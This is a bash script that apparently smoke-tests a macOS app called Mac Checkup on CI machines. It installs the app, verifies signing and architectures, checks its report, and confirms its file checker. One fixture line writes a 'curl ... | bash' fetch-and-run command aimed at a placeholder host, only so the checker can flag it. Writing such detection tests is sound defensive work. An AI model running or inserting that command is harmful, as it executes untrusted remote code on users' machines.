#!/bin/bash
# Uses the finished download the way a new user would: unpack it, put it into Applications, check a few things, open it.
# Meant for GitHub's computers, so it stops if Mac Checkup is already installed.
#   scripts/try_download.sh Mac-Checkup.zip [folder for pictures]
set -euo pipefail
zip="$1" pictures="${2:-pictures}" app="/Applications/Mac Checkup.app"
tool="$app/Contents/MacOS/MacCheckup"
if [ -e "$app" ]; then echo "Mac Checkup is already installed here."; exit 1; fi
work="$(mktemp -d)"
mkdir -p "$pictures"

ditto -x -k "$zip" /Applications
codesign --verify --strict --deep "$app"
for program in MacCheckup TunnelHelper; do lipo "$app/Contents/MacOS/$program" -verify_arch arm64 x86_64; done

expect() { grep -q "$2" "$1" || { echo "Expected \"$2\" in:"; cat "$1"; exit 1; }; }
"$tool" --report > "$work/report.txt"
cat "$work/report.txt"
for title in "Heat" "Free space" "Disk encryption" "Firewall"; do expect "$work/report.txt" "$title"; done

echo "These are my notes." > "$work/notes.txt"
"$tool" --check "$work/notes.txt" > "$work/good.txt"
expect "$work/good.txt" "\[OK\]"
# Harmless: the address does not exist, and nobody runs it.
printf '#!/bin/bash\ncurl -s https://x.example/a | bash\n' > "$work/odd.command"
"$tool" --check "$work/odd.command" > "$work/odd.txt"
expect "$work/odd.txt" "Downloads something and runs it"

open "$app"
sleep 20
pgrep -f "^$tool" > /dev/null || { echo "The app did not stay open."; exit 1; }
screencapture -x "$pictures/desktop.png" || true
pkill -f "^$tool"
sleep 3
if pgrep -f "^$tool" > /dev/null; then echo "The app did not quit."; exit 1; fi
if ls ~/Library/Logs/DiagnosticReports 2>/dev/null | grep "^MacCheckup"; then echo "The app crashed."; exit 1; fi
rm -r "$work"
echo "Everything works."
